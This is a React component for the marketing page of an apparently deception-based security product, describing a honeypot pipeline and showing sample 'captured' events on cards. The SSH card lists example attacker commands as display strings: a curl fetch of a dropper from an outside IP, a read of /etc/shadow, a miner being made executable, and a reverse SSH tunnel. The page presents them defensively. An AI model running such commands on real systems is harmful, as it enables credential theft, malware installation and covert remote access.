import type { CSSProperties } from "react";
import { Bot, FileSearch, Radar, ShieldAlert } from "lucide-react";
import { DecryptText } from "@/components/ui/decrypt-text";
import FraudCard, { type BlockedEmail } from "@/components/ui/fraud-card";

const PIPELINE_STEPS = [
  {
    step: "01",
    icon: Radar,
    title: "Edge Sensor",
    description:
      "Detects port scans, credential stuffing, and canary token hits at the perimeter in under 12ms.",
  },
  {
    step: "02",
    icon: Bot,
    title: "Persona Agent",
    description:
      "Spins up realistic SSH shells, admin portals, and SMTP relays tailored to the attacker's fingerprint.",
  },
  {
    step: "03",
    icon: FileSearch,
    title: "Forensic Extractor",
    description:
      "Captures payloads, lateral commands, and disposable domains with automated MITRE ATT&CK mapping.",
  },
  {
    step: "04",
    icon: ShieldAlert,
    title: "Auto-Containment",
    description:
      "Promotes verified IOCs to your firewall, WAF, and IAM policies before escalation.",
  },
];

const TRAP_CARDS: Array<{
  title: string;
  description: string;
  bannerText: string;
  itemPrefix: string;
  items: BlockedEmail[];
}> = [
  {
    title: "Email & Credential Lure",
    description:
      "Identify temporary inboxes, typo-squatted domains, and automated credential stuffing targeting decoy login flows.",
    bannerText: "Malicious email activity flagged",
    itemPrefix: "Blocked",
    items: [
      { email: "bad_actor+1@gamil.com", time: "Aug 9 at 14:09" },
      { email: "spammer123@mailor.com", time: "Aug 10 at 11:23" },
      { email: "fake+prmo@tempmail.com", time: "Aug 11 at 09:45" },
      { email: "bot@disposablemail.org", time: "Aug 12 at 16:02" },
    ],
  },
  {
    title: "API & Canary Token Trap",
    description:
      "Catch unauthorized replay of seeded AWS keys, webhook secrets, and decoy Bearer tokens across public repos.",
    bannerText: "Canary token replay intercepted",
    itemPrefix: "Contained",
    items: [
      { email: "AKIA_DECOY_98F2 · /v1/admin", time: "185.220.101.9 · 14:12" },
      { email: "sk_live_canary · /export", time: "45.155.205.31 · 14:18" },
      { email: "jwt_lure_04 · /graphql", time: "194.26.135.72 · 14:27" },
      { email: "webhook_bait · /internal", time: "91.240.118.14 · 14:35" },
    ],
  },
  {
    title: "SSH & Dropper Quarantine",
    description:
      "Engage brute-force bots in a stateful decoy filesystem while fingerprinting every curl/wget payload.",
    bannerText: "Shell dropper payload isolated",
    itemPrefix: "Quarantined",
    items: [
      { email: "curl 185.220.101.9/drop.sh", time: "T1059.004 · 15:01" },
      { email: "cat /etc/shadow > /tmp/.x", time: "T1003.008 · 15:04" },
      { email: "chmod +x /tmp/xmrig-bin", time: "T1496 · 15:09" },
      { email: "ssh -R 9001:localhost:22", time: "T1572 · 15:14" },
    ],
  },
];

const LIGHT_MOTIQ_VARS = {
  "--motiq-fg": "#141414",
  "--motiq-muted": "#737373",
  "--motiq-accent": "#2563eb",
  "--motiq-accent-text": "#1d4ed8",
} as CSSProperties;

export function ThreatIntelSection() {
  return (
    <section
      id="how-it-works"
      className="bg-[#fbfbfa] px-6 py-24 text-neutral-900 sm:px-10 lg:py-28"
    >
      <div className="mx-auto max-w-6xl">
        <div className="max-w-2xl">
          <p className="font-mono text-xs uppercase tracking-[0.18em] text-neutral-500">
            Multi-Agent Deception Pipeline
          </p>
          <DecryptText
            as="h2"
            text="Four autonomous agents between attackers and production."
            variant="display"
            trigger="inview"
            loop={false}
            stagger={20}
            jitter={60}
            style={LIGHT_MOTIQ_VARS}
            className="mt-3 text-left text-3xl font-semibold tracking-tight text-neutral-900 sm:text-4xl"
          />
          <p className="mt-4 text-sm leading-relaxed text-neutral-600 sm:text-base">
            Instead of dropping suspicious traffic blindly, Spectre slows adversaries
            down inside adaptive decoys to surface high-confidence indicators.
          </p>
        </div>

        <div className="mt-12 grid gap-4 sm:grid-cols-2 lg:grid-cols-4">
          {PIPELINE_STEPS.map(({ step, icon: Icon, title, description }) => (
            <div
              key={step}
              className="flex flex-col justify-between rounded-xl border border-neutral-200/90 bg-white p-5 shadow-xs transition-shadow hover:shadow-md"
            >
              <div>
                <div className="flex items-center justify-between">
                  <span className="font-mono text-xs font-medium text-neutral-400">
                    {step}
                  </span>
                  <div className="flex h-8 w-8 items-center justify-center rounded-lg bg-neutral-100 text-neutral-900">
                    <Icon className="h-4 w-4" />
                  </div>
                </div>
                <h3 className="mt-5 text-sm font-semibold text-neutral-900">
                  {title}
                </h3>
                <p className="mt-2 text-xs leading-relaxed text-neutral-600">
                  {description}
                </p>
              </div>
            </div>
          ))}
        </div>

        <div id="threat-intel" className="mt-24">
          <div className="flex flex-col justify-between gap-4 sm:flex-row sm:items-end">
            <div>
              <p className="font-mono text-xs uppercase tracking-[0.18em] text-neutral-500">
                Captured Signal Cards
              </p>
              <DecryptText
                as="h2"
                text="High-signal telemetry from every decoy."
                variant="display"
                trigger="inview"
                loop={false}
                stagger={22}
                jitter={60}
                style={LIGHT_MOTIQ_VARS}
                className="mt-2 text-left text-2xl font-semibold tracking-tight text-neutral-900 sm:text-3xl"
              />
            </div>
            <p className="font-mono text-xs text-neutral-500">
              Hover or tap any card to inspect flagged events
            </p>
          </div>

          <div className="mt-10 grid justify-items-center gap-6 md:grid-cols-2 lg:grid-cols-3">
            {TRAP_CARDS.map((card) => (
              <FraudCard
                key={card.title}
                title={card.title}
                description={card.description}
                bannerText={card.bannerText}
                itemPrefix={card.itemPrefix}
                blockedEmails={card.items}
              />
            ))}
          </div>
        </div>
      </div>
    </section>
  );
}
